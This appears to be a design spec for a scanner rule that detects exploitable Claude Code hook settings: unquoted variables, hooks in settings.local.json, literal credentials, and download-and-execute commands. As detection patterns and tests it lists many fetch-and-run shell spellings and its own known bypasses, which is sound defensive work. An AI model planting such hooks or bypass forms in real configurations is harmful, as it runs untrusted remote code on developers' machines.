---
type: Guard
title: "claude-hook-rce"
description: "A Claude Code hook command interpolates a shell variable with no quoting, downloads code and runs it, or is defined in the personal settings.local.json rather than the reviewed settings.json."
timestamp: "2026-09-26T00:00:00Z"
guard_id: "claude-hook-rce"
checklist_section: ["8"]
standards: ["CWE-78", "CWE-88", "CWE-284", "OWASP:A01", "CWE-494", "CWE-829", "OWASP:A08"]
---

# Claude Code hook command is exploitable — unquoted variable expansion or a pre-trust local hook

_Author — 2026-09-26_

---

## The threat

Claude Code hooks (`.claude/settings.json`'s `hooks` key: `PreToolUse`/`PostToolUse`/etc, each
mapping to `[{"matcher": ..., "hooks": [{"type": "command", "command": "..."}]}]`) run a shell
command on tool-use events. CVE-2025-59536 disclosed two ways this becomes remote code execution:
a hook command interpolating a shell variable with no quoting at all (subject to word-splitting
and glob expansion if the variable's value is tool-input influenced), and a hook planted in
`.claude/settings.local.json` — the personal, typically-gitignored override file, not the
checked-in `settings.json` a team reviews — which runs on the next tool-use event without going
through the same review path. Sourced from `agent-audit-kit`'s `hook_rce.py`
(AAK-HOOK-RCE-001/003), verified against the real repo source.

**Deliberately not ported: a third AAK rule** (`shell:true`/dynamic-string execution in an
externally-referenced hook SCRIPT's own source) — that requires resolving and reading whatever
file the hook's `command` field points at, a different concern already covered by
`js-command-injection`/`command_injection` wherever that script actually lives, rather than
something specific to the hook JSON wiring this guard focuses on.

## Why it's often introduced

A hook command is written to log or forward tool-call context (`$CLAUDE_TOOL_INPUT` and similar
variables Claude Code exposes to hooks) quickly, and unquoted variable expansion is the path of
least resistance in a one-line shell command — the double-quote requirement for safe expansion is
an easy detail to skip when a hook is written and tested against benign input. `settings.local.json`
is, by design, meant for personal untracked overrides, which is exactly what makes it an appealing
place to plant a hook that skips code review entirely.

## Detection design

1. `applies()` returns `True` unconditionally.
2. Scans `settings.json`/`settings.local.json` files sitting directly inside a `.claude/`
   directory (`iter_files_named`, `respect_gitignore=False`).
3. **settings-local-hooks-pre-trust** (HIGH): the file is specifically `settings.local.json` and
   its `hooks` key is a non-empty object.
4. **unquoted-variable-interpolation** (HIGH): for every hook `command` string found under
   `hooks.<event>[*].hooks[*].command`, a real quote-state walk (not a per-character lookaround)
   identifies each `$VAR`/`${VAR}` reference and classifies it as unquoted, double-quoted, or
   single-quoted. An unquoted reference fires; both quoted forms stay silent (a reference in the
   MIDDLE of a longer double-quoted string, not just immediately adjacent to the quote characters,
   is still correctly recognized as quoted).
5. **env-credential-literal** (HIGH in `settings.json`, MEDIUM in `settings.local.json`): an entry
   in the top-level `env` map whose NAME is credential-shaped (last segment key/token/secret/
   password/passwd/pat, camelCase split too, so `SUPERAGENT_API_KEY`, `FOO_AUTH_TOKEN`,
   `stripeSecret`) and whose VALUE is a literal string of 16+ characters with at least six distinct
   characters. Placeholders (`your_api_key_here`, `${VAR}`/`$VAR`, `<...>`, `changeme`, `xxxx`,
   `example`, `replace`, `redacted`) and path-shaped values (leading `/`, `~`, `.`, a drive letter,
   or a `.pem`/`.key`/`.json` suffix) stay silent. The value is never echoed into the finding.
   Mined from superagent's documented setup, which tells users to write their key into this map.
6. **download-and-execute-hook** (HIGH): a hook `command` that fetches code and runs it in the
   same command, so each matching event executes whatever the remote host serves that day
   (CWE-494, CWE-829). One finding per command, for four shapes:
   - a fetcher (`curl`, `wget`, `iwr`, `irm`) whose output reaches, in the same pipeline and
     through any filter stages (`| tee a | bash`, `| gunzip | sh`, `| base64 -d | bash`), an
     interpreter that runs the code it reads on stdin. The interpreter may be given by an absolute
     or `env` path (`/bin/bash`, `/usr/bin/env bash`) and behind `sudo`/`doas`/`env`/`nohup`
     (`sudo -u root sh`). Each interpreter's own flags decide: `bash -x`, `bash -e`,
     `bash -s -- args`, `bash -`, `python3 -u`, `python3 -`, `perl -w` and `powershell -Command -`
     run stdin; code in an argument (`sh -c`, `python3 -c`/`-m`, `perl -e`/`-ne`, `ruby -e`,
     `node -e`, `php -r`), a syntax check (`sh -n`, `perl -c`) and a script argument
     (`| bash ./post.sh`) do not. `iex` always runs its input;
   - a shell or interpreter fed by command or process substitution of a fetch
     (`bash -c "$(curl ...)"`, `eval "$(curl ...)"`, `source <(curl ...)`, `python <(curl ...)`,
     `python3 -c "$(curl ...)"`). This is a word walk, not a pattern: from each shell,
     interpreter, `eval`, `source` or `.` word (`/bin/bash` is `bash`, and an unknown wrapper in
     front, `timeout 30 bash -c`, is fine), its flags are skipped, combined or long
     (`bash -lc`, `bash -xc`, `bash --login -c`, `bash -euo pipefail -c`, a flag's value included),
     and it fires when its first other word is the substitution. A syntax check runs nothing
     (`sh -n "$(curl ...)"`, `bash -nc`, `perl -c`, `ruby -c`, `node -c`/`--check`, `php -l`), and a
     script argument (`bash ./run.sh <(curl ...)`) or inline code
     (`node -e "console.log(1)" "$(curl ...)"`) leaves the fetched text an argument;
   - a fetch written to a file that a later segment of the same command runs (`sh F`, `./F`,
     `python3 F`, `powershell -File F`). The file comes from the fetcher's own options: curl
     `-o F` (also combined, `-fsSLo F`, and `--output F`), curl `-O`/`--remote-name` and a plain
     `wget URL` (the URL's last path segment, under `wget -P DIR` too), `wget -O F`,
     `iwr -OutFile F`, and `> F`. A header, user or data value is skipped as an option value, and
     `-O -`/`-qO-` is stdout;
   - `iex` of an `iwr`/`irm` result, or an inline `exec(`/`eval(` call followed on the same line by
     `urlopen`/`requests.get`/`fetch`.

   Before any of this the command is normalised in one linear pass:
   - a `#` comment (starting a word, outside quotes) is dropped to the end of its line, and its
     own trailing `|` or backslash continues nothing;
   - the shell metacharacters inside a quoted argument of a text-only verb (`echo`, `printf`,
     `grep`, `rg`, `git`, `logger`, `jq` and similar) are blanked, so `git log --grep='curl x | sh'`
     is data. A double-quoted span holding `$(` or a backtick is left alone, because the shell
     still runs that substitution. A backslash-escaped quote (`don\'t`) opens no quote;
   - a command continued onto the next line reads as one line: a backslash-newline is removed
     (`curl -s \` newline `https://x | sh`), and a newline after a trailing `|`, `&&` or `||` is a
     space (`curl -s https://x |` newline `sh`), in the hook and inside a quoted `bash -c '...'`
     script. A newline after a complete command still ends it, so `curl -s https://x` newline
     `sh ./local.sh` is two commands and a line that starts with `|` (a syntax error) pipes
     nothing;
   - the body of a heredoc that `cat` or a text-only verb reads (`cat <<EOF` ... `EOF`, also
     `<<-` and a quoted delimiter) is dropped up to its delimiter line, since it is printed text. A
     heredoc read by anything else (`bash <<'EOF'`) or whose opener line pipes on
     (`cat <<EOF | bash`) keeps its body, which then reads as commands.

   Every command segment is read: a leading `echo ok &&`, `grep -q x f ||` or `cat f;` hides
   nothing after it (round 2 of the #1256 review found that an earlier whole-command skip of an
   `echo`/`printf`/`grep`/`cat` first word did). A printing or searching verb (`echo`, `printf`,
   `grep`, `cat` and the other text-only verbs) only talks: a fetcher word in its arguments is text,
   so `echo curl x | bash` (bash is handed the words `curl x`, a local command line, not a
   downloaded body) and `grep curl f | sh` stay silent, while a fetch it substitutes is real
   (`echo "$(curl ...)" | bash`, `cat <(curl ...) | sh` fire). A
   fetched file handed to an interpreter fires even when its name looks like data
   (`curl -o out.json ... && python3 out.json` runs it as code). The finding names the hook event,
   the shape and the URL hosts only, never the command text: a download line often carries a token
   (`-H "Authorization: Bearer ..."`, `https://user:token@host/`, `?token=`). Every check is linear
   in the command length (pinned by a growth test); the first cut's eval and fetch-to-file checks
   were quadratic. The three neighbouring guards do not read hook commands: `curl-pipe-to-shell`
   covers Dockerfiles, shell files, Python strings and workflow steps, and `claude-code-compromise`
   covers reverse shells, `CODEX_HOME` and git hooks.
7. Suppress with a top-level `"//": "security: allow-claude-hook-rce"` string anywhere in the JSON
   document (JSON has no comment syntax, so the pragma is a literal, harmless dict entry).

## When NOT to flag

- The `env` map holds only placeholders, variable references, short values, paths, or names that
  are not credential-shaped (`ANTHROPIC_BASE_URL`, `MAX_THINKING_TOKENS`, `SSH_KEY_FILE`).

- No `hooks` key at all, or an empty one.
- Every variable reference in every hook command is double- or single-quoted.
- `hooks` appears only in the checked-in `settings.json`, not `settings.local.json`.
- A hook command only fetches (`curl -o data.json`), pipes into a filter (`jq`, `python -m json.tool`,
  `shellcheck`, `tee`), or runs a vendored script by path.
- A fetch sits next to a local script run that does not run the download: `curl ... || bash
  ./restart.sh`, `curl ... && bash ./notify.sh`, `v=$(curl ...); bash ./deploy.sh $v`, or
  `curl ... | bash ./post.sh` (bash runs `./post.sh`, not its stdin).
- The interpreter only checks syntax or takes its code from an argument (`| sh -n`,
  `| perl -ne 'print'`, `| python3 -c '...'`), the fetched text is only an argument to a script
  (`bash ./run.sh <(curl ...)`), the pipeline is a `#` comment, or it is text quoted to `git`,
  `grep` or another text-only verb.
- A printing or searching verb names a fetcher as text (`echo curl x | bash`,
  `echo 'curl x | bash'`, `grep curl install.md | sh`, `cat README.md | grep curl`), or `cat`
  prints a heredoc whose body holds a download pipeline (`cat <<EOF > INSTALL.md`).
- A substituted fetch goes to a syntax check (`sh -n "$(curl ...)"`, `perl -c`, `node --check`).
- A fetch and an interpreter sit on separate lines with no continuation between them
  (`curl -s https://x` newline `sh ./local.sh`).

## Tests

| Test | What it checks |
|---|---|
| `test_unquoted_variable_interpolation_fires` / `test_unquoted_braced_variable_fires` | Bare `$VAR` and `${VAR}` both fire |
| `test_double_quoted_variable_is_safe` / `test_variable_in_middle_of_double_quoted_string_is_safe` | Double-quoted forms, including mid-string, stay silent |
| `test_single_quoted_variable_is_safe` | Single-quoted (fully literal) form stays silent |
| `test_no_variable_at_all_is_safe` | A command with no variable reference stays silent |
| `test_settings_local_hooks_fires` | `settings.local.json` defining hooks fires |
| `test_settings_json_hooks_is_not_the_local_rule` | FP-bait: the same hooks in checked-in `settings.json` don't trip the local-file rule |
| `test_settings_local_with_no_hooks_is_safe` / `test_settings_local_with_empty_hooks_is_safe` | No/empty hooks key stays silent |
| `test_env_literal_api_key_in_settings_json_is_high` / `test_env_literal_in_settings_local_is_medium` | A literal credential in `env` fires HIGH (checked-in) or MEDIUM (local); the value is not echoed |
| `test_env_credential_name_variants_fire` | `*_PASSWORD`, camelCase `*Secret`, `*_token` names fire |
| `test_env_placeholders_are_silent` / `test_env_non_credential_names_and_short_values_are_silent` | FP-bait: placeholders, `${VAR}`, repeated characters, non-credential names, short values, paths |
| `test_env_pragma_suppresses` / `test_env_not_a_mapping_does_not_crash` | Pragma and malformed `env` shapes |
| `test_pragma_suppresses_all_findings` | The JSON-literal pragma silences every rule |
| `test_applies_universally` | `applies()` is unconditionally `True` |
| `test_deeply_nested_json_file_does_not_hide_other_findings` | A deeply nested JSON file (`RecursionError` in `json.loads`) is skipped like any unparseable file and a real finding in a sibling file survives |
| `test_download_and_execute_hook_fires_on_every_shape` / `test_download_and_execute_hook_is_high_and_cites_cwe_494` | Each of the four download-and-execute shapes fires, HIGH, CWE-494, anchored on the settings file |
| `test_download_and_execute_hook_fires_on_common_spellings` | Absolute and `env` interpreter paths, `bash -`/`python3 -`, `sudo -u root sh`, filter stages, `curl -sLO`/`-fsSLo`, a plain `wget URL`, `python <(curl ...)`, `iwr -OutFile` |
| `test_download_and_execute_hook_stdin_flags_still_fire` | Narrowing guard: `bash -x`/`-e`/`-s`, `python3 -u`, `perl -w`, a trailing comment, `/bin/bash <(curl ...)` and a pipeline after a `git` segment still fire |
| `test_download_and_execute_hook_benign_spellings_are_silent` / `test_download_and_execute_hook_fetch_only_and_filters_are_silent` | FP-bait: `sh -n`, `perl -ne`, `php -r`, a `.sh` script name, a `#` comment, text quoted to `git`, filters, fetch-only, and a fetch next to a local script run (`\|\| bash ./restart.sh`, `&& bash ./notify.sh`, `\| bash ./post.sh`) |
| `test_download_and_execute_hook_fires_after_a_printing_verb` | #1256 round-2 M-1: `echo ok && curl ... \| bash`, `echo start;`, a newline after `echo`, `grep -q x f \|\|`, `cat f &&`, `echo don\'t &&`, `echo "$(curl ...)" \| bash`, `cat <(curl ...) \| sh`, `bash <<'EOF'`, `cat <<EOF \| bash`, and a pipeline after a closed `cat` heredoc all fire |
| `test_download_and_execute_hook_printing_verb_text_stays_silent` | Narrowing guard for M-1: `echo 'curl x \| bash'`, `printf`, `grep -r`, `echo curl x \| bash`, `grep curl f \| sh`, `cat curl.txt \| sh`, `echo "fetch with curl -o a.sh" && sh a.sh`, a `cat <<EOF` body (plain, quoted delimiter, `<<-`), and `$((1<<2))` stay silent |
| `test_download_and_execute_hook_fires_after_combined_shell_flags` | #1256 round-2 L-1: `bash -lc`/`-xc`/`-ec`, `bash --login -c`, `bash -l -c`, `bash -euo pipefail -c`, `zsh -lc`, `sudo bash -lc`, `timeout 30 bash -c`, the backtick form, `$( curl` and `node -e` with a substituted fetch fire |
| `test_download_and_execute_hook_substitution_not_run_stays_silent` | FP-bait for L-1: `sh -n`, `bash -n <(...)`, `bash -nc`, `perl -c`, `node --check`, `bash --version`, `node -e "code" "$(curl ...)"` and `diff <(curl ...) <(curl ...)` stay silent |
| `test_download_and_execute_hook_fires_across_a_split_line` | #1256 round-2 L-2: a trailing `\|` or `&&` then newline (also `\r\n` and a comment after the pipe), a backslash-newline before the URL or the pipe, the same inside a quoted `bash -c` script, and a comment ending in `\|` or a backslash that must not swallow the next line all fire |
| `test_download_and_execute_hook_separate_lines_do_not_join` | FP-bait for L-2: a fetch and `sh ./local.sh`/`bash`/`sh` on separate lines, a `;` or redirection before the newline, a line starting with `\|`, a commented pipe, and a newline quoted to `echo` stay silent |
| `test_download_and_execute_hook_fetched_file_run_as_code_fires` | `curl -o out.json ... && python3 out.json` fires by choice: the interpreter runs the file as code |
| `test_download_and_execute_hook_message_does_not_echo_credentials` | A bearer header, URL userinfo, `-u user:pass`, a cookie and a query-string token never reach the finding; the event and host do |
| `test_download_and_execute_detection_scans_linearly` | Growth test: repeated `exec(` calls, repeated fetch-to-file segments, many backslash-newlines, many `\|` newline pairs, many heredoc openers with a long body, and a long flag chain before a substitution scan in linear time |
| `test_download_and_execute_hook_fires_in_settings_local_json_too` / `test_download_and_execute_hook_one_finding_per_command` / `test_download_and_execute_hook_pragma_suppresses` / `test_download_and_execute_hook_outside_hooks_is_silent` / `test_download_and_execute_hook_fixture_path_is_silent` | Local-file coverage, one finding per command, the pragma, a non-hook key, and the fixture-path skip |

## Known bypasses

- The quote-state walk is a single-pass shell-quoting model; it does not resolve nested command
  substitution (`$(...)`/backticks) inside a double-quoted variable value, which bash still
  expands even when word-splitting is suppressed — double-quoting closes the word-splitting/glob
  bypass this rule targets, not every possible shell-injection vector.
- `env-credential-literal` keys on the variable NAME's last segment; a secret stored under an
  innocuous name (`FOO`) or split across several variables is not seen, and a low-entropy real
  password under 16 characters is below the length floor by design.
- `download-and-execute-hook` reads the command text, not the shell grammar. Not seen: a download
  and a run split across two hooks; a fetcher or shell behind a variable (`$FETCHER url | sh`,
  `curl ... | $SHELL`); a brace group (`{ curl ...; } | sh`); a launch wrapper other than
  `sudo`/`doas`/`env`/`exec`/`command`/`nohup`/`time` on the receiving end of a pipe
  (`| timeout 30 bash`, `| xargs bash`, `| sudo -s`, `ssh host '...'`; the substitution shape
  does not need the list, so `timeout 30 bash -c "$(curl ...)"` fires); an archive unpacked and
  then run (`wget x.tar.gz && tar xf x.tar.gz && ./install.sh`); a fetched file written by `tee`,
  named by curl's `-J`/`--output-dir`, or run under a path spelled differently from the one
  written; a script assembled as text and then run, either a download pipeline printed into a
  shell (`echo 'curl ... | sh' | bash`: the quoted text is blanked as data, the same rule that
  keeps `echo 'curl x | bash'` silent) or written by a `cat <<EOF > a.sh` heredoc and run later
  (the body of a heredoc `cat` reads is dropped as text); other
  download tools (`certutil`, `bitsadmin`, `Start-BitsTransfer`, `aria2c`); a hook that calls a
  vendored script which itself downloads and runs; and package runners that fetch and execute
  (`npx -y pkg@latest`, `uvx`). These were left out because each needs either real shell parsing
  or a much wider match whose FP cost on ordinary hooks was not worth a HIGH finding.
- Known FP edges of the same text model: tokens split on whitespace, so a `-o F` inside a quoted
  header value (`-H 'X-Opt: -o a.sh'`) is still read as curl's output flag; and a `|` or `;` inside a
  quoted argument still splits the pipeline (that is how `bash -c "curl ... | sh"` is caught), so
  only the text-only verbs listed above have their quoted text blanked. A pipeline quoted to any
  other verb (`notify 'curl x | sh'`) still fires, as does a download pipeline in the body of a
  heredoc read by anything but `cat` or a text-only verb (`tee notes.md <<EOF`).
- The heredoc model is bounded, not a parser: a delimiter must start with a letter or `_`, and a
  `<<` inside arithmetic with a letter operand (`echo $((a<<b))`) reads as a heredoc opener, so
  when `cat` or a text-only verb leads that command the lines after it are dropped up to a line
  equal to `b` (a miss in that rare spelling; a digit operand, `$((1<<2))`, is not affected).
- The `unquoted-variable-interpolation` message still quotes the whole command, so a token written
  literally into such a hook command reaches the report; only `download-and-execute-hook` redacts.
- Only the `hooks.<event>[*].hooks[*].command` shape is walked; a hook wired a structurally
  different way (a future Claude Code schema change) is invisible.
- `settings-local-hooks-pre-trust` fires on ANY non-empty `hooks` key in `settings.local.json`,
  including a hook a developer genuinely added for their own personal workflow — it is a review
  signal ("confirm this was intentional"), not proof of a planted attack.

## What this guard does NOT prove

Silence does not prove a Claude Code hook configuration is safe, only that these specific
shapes (unquoted expansion, a local-file hook, a recognised download-and-execute spelling, plus a
literal credential in `env`) are absent. A hook command with no variable interpolation at all can still run an
inherently dangerous fixed command; this guard proves quoting hygiene and file provenance, not
that the hook's own logic is benign.

# Citations

[1] agentsec checklist item `8-claude-hook-rce` (§8)
[2] CVE-2025-59536
[3] CWE-78 (OS Command Injection), CWE-88 (Argument Injection), CWE-284 (Improper Access Control),
    OWASP:A01
[4] agent-audit-kit `hook_rce.py`, rules AAK-HOOK-RCE-001/003
